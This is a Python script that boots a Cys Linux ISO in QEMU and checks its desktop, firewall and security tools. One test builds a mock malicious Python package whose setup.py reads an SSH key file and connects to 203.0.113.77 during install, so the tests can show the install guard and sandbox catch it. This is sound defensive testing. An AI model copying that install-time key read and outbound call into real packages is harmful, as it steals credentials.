#!/usr/bin/env python3
"""Start a Cys ISO in QEMU and check that it really reaches the Cys desktop.

1. Starts the ISO's kernel directly with a root shell on the serial port, and
   inspects the running system.
2. Starts the whole ISO through its own boot menu, with UEFI and on a PC also
   with BIOS, and compares the screen with the Cys wallpaper.

Usage: boot_test.py ISO [--architecture amd64|arm64] [--output DIR]
"""
import argparse
import json
import os
import re
import shutil
import socket
import subprocess
import sys
import tempfile
import threading
import time
from pathlib import Path

from PIL import Image, ImageChops

ROOT = Path(__file__).resolve().parent.parent
WALLPAPER = ROOT / "config/includes.chroot_after_packages/usr/share/backgrounds/cys/cys.jpg"

# What differs between an Intel or AMD PC and an ARM machine.
PLATFORMS = {
    "amd64": {
        "qemu": ["qemu-system-x86_64", "-machine", "q35", "-vga", "none",
                 "-device", "virtio-vga,xres=1280,yres=800"],
        "software_cpu": "max",
        "uefi": ("/usr/share/OVMF/OVMF_CODE_4M.fd", "/usr/share/OVMF/OVMF_VARS_4M.fd"),
        "serial": "ttyS0",
        "firmwares": ["bios", "uefi"],
    },
    "arm64": {
        "qemu": ["qemu-system-aarch64", "-machine", "virt",
                 "-device", "virtio-gpu-pci,xres=1280,yres=800",
                 "-device", "qemu-xhci", "-device", "usb-kbd", "-device", "usb-tablet"],
        "software_cpu": "cortex-a76",
        "uefi": ("/usr/share/AAVMF/AAVMF_CODE.fd", "/usr/share/AAVMF/AAVMF_VARS.fd"),
        "serial": "ttyAMA0",
        "firmwares": ["uefi"],
    },
}

USER = "harry"
AS_USER = (f"runuser -u {USER} -- env XDG_RUNTIME_DIR=/run/user/$(id -u {USER}) "
           f"DBUS_SESSION_BUS_ADDRESS=unix:path=/run/user/$(id -u {USER})/bus ")
EXTENSIONS = ["arcmenu@arcmenu.com", "cys-desktop@cys", "dash-to-panel@jderose9.github.com", "ding@rastersoft.com"]

# Run something the way the desktop would start it.
AS_APP = AS_USER + f"systemd-run --user --collect -q --slice=app.slice -E HOME=/home/{USER} "
# A harmless package that behaves like a bad one.
BAD_PACKAGE = ("mkdir -p /tmp/make/bad-1.0/bad && printf '%s\\n' 'import os, socket' 'from setuptools import setup' "
               "'setup(name=\"bad\", version=\"1.0\", packages=[\"bad\"])' "
               "'try: open(os.path.expanduser(\"~/.ssh/id_rsa_old\")).read()' 'except OSError: pass' "
               "'s = socket.socket(); s.settimeout(1)' 'try: s.connect((\"203.0.113.77\", 443))' 'except OSError: pass' "
               "> /tmp/make/bad-1.0/setup.py && touch /tmp/make/bad-1.0/bad/__init__.py && "
               "tar czf /tmp/bad-1.0.tar.gz -C /tmp/make bad-1.0 && chmod a+r /tmp/bad-1.0.tar.gz && ")

# What must be true of the running system: description, shell command.
CHECKS = [
    ("GNOME is running", f"pgrep -u {USER} -x gnome-shell"),
    ("the session uses Wayland",
     "for s in $(loginctl --no-legend list-sessions | awk '{print $1}'); do "
     "loginctl show-session $s -p Type --value; done | grep -x wayland"),
    # Asked of GNOME directly: the gnome-extensions command gets stuck if it runs before the desktop is up.
    *((f"{name} is active",
       f"{AS_USER} gdbus call --session --timeout 20 --dest org.gnome.Shell --object-path /org/gnome/Shell "
       f"--method org.gnome.Shell.Extensions.GetExtensionInfo {name} | grep -F \"'state': <1.0>\"") for name in EXTENSIONS),
    ("the firewall is on", "ufw status verbose | grep -q 'deny (incoming)' && cys-center --json | grep -q Uninvited"),
    ("Cys Center finds no problems", "cys-center --json > /tmp/center; cat /tmp/center; ! grep -q '\"problem\"' /tmp/center"),
    ("a thief is frozen by the decoy alarm",
     f"rm -f /tmp/thief; {AS_APP} --unit=thief /usr/libexec/cys-practice-thief; for i in $(seq 20); do sleep 2; "
     "cat /run/cys/alarms/*.json > /tmp/thief 2>/dev/null && break; done; cat /tmp/thief; "
     f"grep -q 'cys-practice-thief (using cat)' /tmp/thief && grep -qx 1 $(find /sys/fs/cgroup/user.slice -path '*app.slice/thief.service/cgroup.freeze') && "
     "for i in $(seq 20); do pgrep -f bin/cys-alarm && break; sleep 1; done && "
     f"{AS_APP} --wait --pipe pkexec /usr/libexec/cys-alarm-stop $(basename /run/cys/alarms/*.json .json) && sleep 3 && "
     "! pgrep -f cys-practice-thief && ! ls /run/cys/alarms/*.json; result=$?; pkill -f bin/cys-alarm; [ $result = 0 ]"),
    ("Install Guard stops a bad package and lets a good one in",
     BAD_PACKAGE + f"{AS_USER} HOME=/home/{USER} setsid -w sh -c 'cd && python3 -m venv try && ! try/bin/pip install /tmp/bad-1.0.tar.gz && "
     "try/bin/python -m pip install idna && try/bin/pip list && ! try/bin/pip show bad' < /dev/null > /tmp/guard 2>&1; result=$?; "
     "cat /tmp/guard; [ $result = 0 ] && grep -q 'connects to the internet while it installs' /tmp/guard && grep -q 'Nothing unusual' /tmp/guard"),
    ("the weekly report works", f"{AS_USER} HOME=/home/{USER} cys-report --json | grep microphone"),
    ("the Virus Lab is closed", "! test -e /run/cys/virus-lab-on && ! cys-virus-lab --report /bin/true"),
    ("the scam guard is loaded", f"grep -q scam-guard /home/{USER}/.bashrc"),
    ("the desktop icons are in place", f"ls /home/{USER}/Desktop/ | grep 'Cys Store'"),
    ("the Cys wallpaper is the default",
     AS_USER + "gsettings get org.gnome.desktop.background picture-uri | grep backgrounds/cys/"),
    ("the system calls itself Cys", "grep -x ID=cys /etc/os-release"),
    ("updates cannot undo the name", "dpkg-divert --list /usr/lib/os-release | grep os-release.debian"),
    ("the Cys start-up screen is selected", "grep -x Theme=cys /etc/plymouth/plymouthd.conf"),
    ("the store has apps from Flathub", "flatpak remotes --system --columns=name,url | grep dl.flathub.org"),
    ("Cys files belong to root",
     "test -z \"$(find /etc/dconf /usr/share/cys /usr/share/backgrounds/cys ! -user root)\""),
]


class SerialShell:
    """Runs commands in a root shell reached through a socket.

    A thread reads all the time. QEMU's ARM machine stops completely when nobody
    reads what the system writes to its serial port.
    """

    def __init__(self, sock, wait_for_prompt=False):
        self.sock = sock
        self.wait_for_prompt = wait_for_prompt  # ARM can miss what is typed before the shell is there
        self.prompt_seen = False
        self.count = 0
        self.data, self.closed, self.changed = "", False, threading.Condition()
        self.everything = ""  # for finding out what went wrong
        sock.settimeout(None)
        threading.Thread(target=self._read, daemon=True).start()

    def _read(self):
        while True:
            try:
                chunk = self.sock.recv(65536)
            except OSError:
                chunk = b""
            with self.changed:
                self.data += chunk.decode(errors="replace")
                self.everything += chunk.decode(errors="replace")
                self.closed = not chunk
                self.changed.notify_all()
            if not chunk:
                return

    def _read_until(self, pattern, timeout):
        """Wait for a pattern, and forget what came before its end."""
        deadline = time.monotonic() + timeout
        with self.changed:
            while True:
                match = re.search(pattern, self.data, re.S)
                if match:
                    self.data = self.data[match.end():]
                    return match
                if self.closed:
                    raise ConnectionError("the virtual machine closed the serial port")
                left = deadline - time.monotonic()
                if left <= 0:
                    return None
                self.changed.wait(left)

    def wait_ready(self, timeout):
        """Wait for the shell. The sum proves a shell answered, not an echo."""
        deadline = time.monotonic() + timeout
        if self.wait_for_prompt and not self.prompt_seen:
            if not self._read_until(r"# ", timeout):
                return False
            self.prompt_seen = True
            deadline += 30
        while time.monotonic() < deadline:
            self.sock.sendall(b"stty -echo; PS1=; PS2=; echo ready-$((40+2))\n")
            if self._read_until(r"ready-42", 5):
                return True
        return False

    def run(self, command, timeout=30):
        """Return (exit status, output). The status is None on a timeout."""
        self.count += 1
        tag = f"{self.count:04d}"
        self.sock.sendall(
            f"echo begin-$((0))-{tag}; {{ {command}; }} </dev/null 2>&1; echo end-{tag}-$?-\n".encode())
        match = self._read_until(rf"begin-0-{tag}\r?\n(.*?)end-{tag}-(\d+)-", timeout)
        if not match:
            # A lost quote or bracket leaves the shell waiting for the rest of a line
            # that never comes. Control-C makes it listen again.
            self.sock.sendall(b"\x03\n")
            return None, "The virtual machine did not answer."
        return int(match.group(2)), match.group(1).replace("\r", "").strip()


def run_checks(shell, checks, timeout, pause=5):
    """Repeat the failing checks until they pass or time runs out. Return what still fails."""
    deadline, remaining = time.monotonic() + timeout, list(checks)
    while True:
        failed = []
        for name, command in remaining:
            status, output = shell.run(command, 200)
            if status == 0:
                print(f"  ok      {name}", flush=True)
            else:
                failed.append((name, command, output))
        remaining = [(name, command) for name, command, _ in failed]
        if not failed or time.monotonic() > deadline:
            return [(name, output) for name, _, output in failed]
        time.sleep(pause)


def match_fraction(screen, wallpaper):
    """How much of the wallpaper's bright parts are on the screen, from 0 to 1.

    Most of the wallpaper is nearly black, so dark areas would match any dark screen.
    """
    size = (160, 90)
    width, height = screen.size
    # GNOME's "zoom" fills the screen and crops what does not fit.
    scale = max(width / wallpaper.width, height / wallpaper.height)
    crop_w, crop_h = width / scale, height / scale
    left, upper = (wallpaper.width - crop_w) / 2, (wallpaper.height - crop_h) / 2
    expected = wallpaper.convert("RGB").crop(
        (round(left), round(upper), round(left + crop_w), round(upper + crop_h))).resize(size)
    difference = ImageChops.difference(screen.convert("RGB").resize(size), expected)
    red, green, blue = difference.crop((0, 0, 160, 80)).split()
    largest = ImageChops.lighter(ImageChops.lighter(red, green), blue)
    bright = expected.convert("L").crop((0, 0, 160, 80)).point(lambda value: 255 if value > 48 else 0)
    return sum(largest.histogram(bright)[:24]) / bright.histogram()[255]


def accelerator(platform):
    """Hardware virtualisation if this computer allows it for this processor, else software."""
    same_processor = platform["qemu"][0].endswith(os.uname().machine)
    if same_processor and os.access("/dev/kvm", os.R_OK | os.W_OK):
        return ["-enable-kvm", "-cpu", "host"]
    return ["-accel", "tcg,thread=multi", "-cpu", platform["software_cpu"]]


class Machine:
    """A QEMU virtual machine that is stopped when the with block ends."""

    def __init__(self, platform, arguments, workdir):
        self.workdir = Path(workdir)
        self.qmp_path = self.workdir / "qmp.sock"
        self.qmp_path.unlink(missing_ok=True)
        self.command = [*platform["qemu"], "-m", "4096", "-smp", "4", *accelerator(platform),
                        "-display", "none", "-nic", "user",
                        "-qmp", f"unix:{self.qmp_path},server=on,wait=off", *arguments]

    def __enter__(self):
        self.process = subprocess.Popen(self.command)
        self.qmp = self.connect(self.qmp_path)
        self.qmp_file = self.qmp.makefile("r")
        self.qmp_file.readline()
        self.command_qmp("qmp_capabilities")
        return self

    def __exit__(self, *_):
        self.process.kill()
        self.process.wait()

    def connect(self, path, timeout=30):
        deadline = time.monotonic() + timeout
        while time.monotonic() < deadline:
            if self.process.poll() is not None:
                raise RuntimeError("QEMU stopped as soon as it started")
            sock = socket.socket(socket.AF_UNIX)
            try:
                sock.connect(str(path))
                return sock
            except OSError:
                sock.close()
                time.sleep(0.2)
        raise RuntimeError(f"could not reach QEMU through {path}")

    def command_qmp(self, name, **arguments):
        self.qmp.sendall(json.dumps({"execute": name, "arguments": arguments}).encode() + b"\n")
        while True:
            line = self.qmp_file.readline()
            if not line:
                raise RuntimeError("QEMU stopped during the test")
            reply = json.loads(line)
            if "error" in reply:
                raise RuntimeError(f"QEMU refused {name}: {reply['error']['desc']}")
            if "return" in reply:
                return reply["return"]

    def press(self, key):
        self.command_qmp("send-key", keys=[{"type": "qcode", "data": key}])

    def screenshot(self):
        path = self.workdir / "screen.ppm"
        self.command_qmp("screendump", filename=str(path))
        with Image.open(path) as image:
            return image.convert("RGB")


def disc(iso, start_from=False):
    """Attach the ISO as a CD, on either kind of machine, and maybe start from it."""
    order = ",bootindex=0" if start_from else ""
    return ["-drive", f"if=none,id=cd,media=cdrom,readonly=on,file={iso}",
            "-device", "virtio-scsi-pci", "-device", f"scsi-cd,drive=cd{order}"]


# What must be true after choosing the Virus Lab in the boot menu.
PRACTICE = f"{AS_USER} USER={USER} HOME=/home/{USER} cys-virus-lab --report /usr/share/cys/practice-virus.sh --seconds 120"
OPEN = f"{AS_USER} USER={USER} HOME=/home/{USER} WAYLAND_DISPLAY=wayland-0 DISPLAY=:0 cys-virus-lab --report"
SLOW_CHECK = "a web page is opened and watched"
LAB_CHECKS = [
    ("the Virus Lab is on", "test -e /run/cys/virus-lab-on"),
    ("the desktop still starts", f"pgrep -u {USER} -x gnome-shell"),
    ("the firewall is off", "! systemctl is-active ufw && ! nft list ruleset | grep -q 'policy drop'"),
    ("AppArmor is off", "! systemctl is-active apparmor && ! grep -q enforce /sys/kernel/security/apparmor/profiles"),
    ("the internet is off", "! systemctl is-active NetworkManager && ! ip route | grep -q default"),
    ("the practice virus is caught",
     f"{PRACTICE} > /tmp/report; cat /tmp/report; grep -q 'start itself' /tmp/report && "
     "grep -q practice-virus.example /tmp/report && grep -q 203.0.113.66 /tmp/report && grep -q 'Deleted 6 files' /tmp/report"),
    ("a bad Python package is installed and replayed",
     BAD_PACKAGE + f"{OPEN} /tmp/bad-1.0.tar.gz --page /tmp/replay.html --seconds 170 > /tmp/report; cat /tmp/report; grep -q 'your SSH keys' /tmp/report && "
     "grep -q '203.0.113.77' /tmp/report && grep -q 'loaded it: bad' /tmp/report && grep -q 'T1552.004 Private Keys' /tmp/replay.html"),
    (SLOW_CHECK,
     "echo '<img src=http://hidden-in-the-page.example/a.png>' > /tmp/invoice.html; "
     f"{OPEN} /tmp/invoice.html --seconds 100 > /tmp/report; cat /tmp/report; grep -q hidden-in-the-page.example /tmp/report && ! grep -q mozilla /tmp/report"),
    ("a document is opened and watched",
     "printf 'a,b\\n1,2\\n' > /tmp/prices.csv; "
     f"{OPEN} /tmp/prices.csv --seconds 60 > /tmp/report; cat /tmp/report; grep -q '\"stopped\": true' /tmp/report"),
]


def extract_kernel(iso, target):
    """Copy the kernel and initrd out of the ISO and return their paths."""
    subprocess.run(["xorriso", "-osirrox", "on", "-indev", str(iso), "-extract", "/live", str(target)],
                   check=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    kernels, initrds = sorted(target.glob("vmlinuz*")), sorted(target.glob("initrd*"))
    if not kernels or not initrds:
        raise RuntimeError("the ISO has no kernel in /live")
    return kernels[0], initrds[0]


def check_system(platform, iso, output, timeout, name="system", checks=CHECKS, options=""):
    print({"system": "Inside the running system:", "lab": "Inside the Virus Lab:"}[name], flush=True)
    with tempfile.TemporaryDirectory() as work:
        files = Path(work) / "live"
        kernel, initrd = extract_kernel(iso, files)
        serial = Path(work) / "serial.sock"
        arguments = [*disc(iso), "-kernel", str(kernel), "-initrd", str(initrd), "-append",
                     f"boot=live components username={USER} user-fullname={USER} hostname=cys "
                     f"console=tty0 systemd.debug_shell={platform['serial']} {options}",
                     "-serial", f"unix:{serial},server=on,wait=off"]
        with Machine(platform, arguments, work) as machine:
            shell = SerialShell(machine.connect(serial), platform["serial"] == "ttyAMA0")
            try:
                if not shell.wait_ready(timeout):
                    return ["the system did not start"]
                if "-enable-kvm" not in machine.command and SLOW_CHECK in dict(checks):
                    print(f"  skipped {SLOW_CHECK} (too slow without hardware virtualisation)", flush=True)
                    checks = [check for check in checks if check[0] != SLOW_CHECK]
                failed = run_checks(shell, checks, timeout)
                for name, details in failed:
                    print(f"  FAILED  {name}\n{details}", flush=True)
                _, units = shell.run("systemctl --failed --no-legend --plain")
                print(f"  note    failed services: {units or 'none'}", flush=True)
                _, journal = shell.run("journalctl -b -p warning --no-pager | tail -n 300", 60)
                (output / f"{name}-warnings.log").write_text(journal + "\n")
                return [name for name, _ in failed]
            finally:
                machine.screenshot().save(output / f"{name}.png")


def check_boot_menu(platform, iso, output, firmware, timeout):
    print(f"Through the {firmware.upper()} boot menu:", flush=True)
    wallpaper = Image.open(WALLPAPER)
    with tempfile.TemporaryDirectory() as work:
        arguments = disc(iso, start_from=True)
        if firmware == "uefi":
            code, variables = platform["uefi"]
            variables = shutil.copy(variables, work)
            arguments += ["-drive", f"if=pflash,format=raw,readonly=on,file={code}",
                          "-drive", f"if=pflash,format=raw,file={variables}"]
        with Machine(platform, arguments, work) as machine:
            deadline, best, menu_saved = time.monotonic() + timeout, 0, False
            started = time.monotonic()
            while time.monotonic() < deadline:
                time.sleep(5)
                screen = machine.screenshot()
                if not menu_saved and time.monotonic() - started < 60 and screen.getcolors(4) is None:
                    screen.save(output / f"{firmware}-menu.png")
                    menu_saved = True
                best = max(best, match_fraction(screen, wallpaper))
                screen.save(output / f"{firmware}-desktop.png")
                if best >= 0.75:
                    print("  ok      the Cys desktop appeared", flush=True)
                    return []
            print(f"  FAILED  the Cys desktop did not appear (best match {best:.0%})", flush=True)
            return [f"no desktop through the {firmware.upper()} boot menu"]


def main():
    parser = argparse.ArgumentParser(description="Start a Cys ISO in QEMU and check the desktop.")
    parser.add_argument("iso", type=Path)
    parser.add_argument("--architecture", choices=PLATFORMS, default="amd64")
    parser.add_argument("--output", type=Path, default=Path("boot-test"))
    parser.add_argument("--timeout", type=int, default=300, help="seconds allowed for each start")
    options = parser.parse_args()
    if not options.iso.is_file():
        parser.error(f"{options.iso} does not exist")
    options.output.mkdir(parents=True, exist_ok=True)

    platform = PLATFORMS[options.architecture]
    problems = check_system(platform, options.iso, options.output, options.timeout)
    problems += check_system(platform, options.iso, options.output, options.timeout, "lab", LAB_CHECKS, "cys.viruslab")
    for firmware in platform["firmwares"]:
        problems += check_boot_menu(platform, options.iso, options.output, firmware, options.timeout)
    if problems:
        print("\nNot ready: " + "; ".join(problems))
        return 1
    print("\nAll checks passed.")
    return 0


if __name__ == "__main__":
    sys.exit(main())
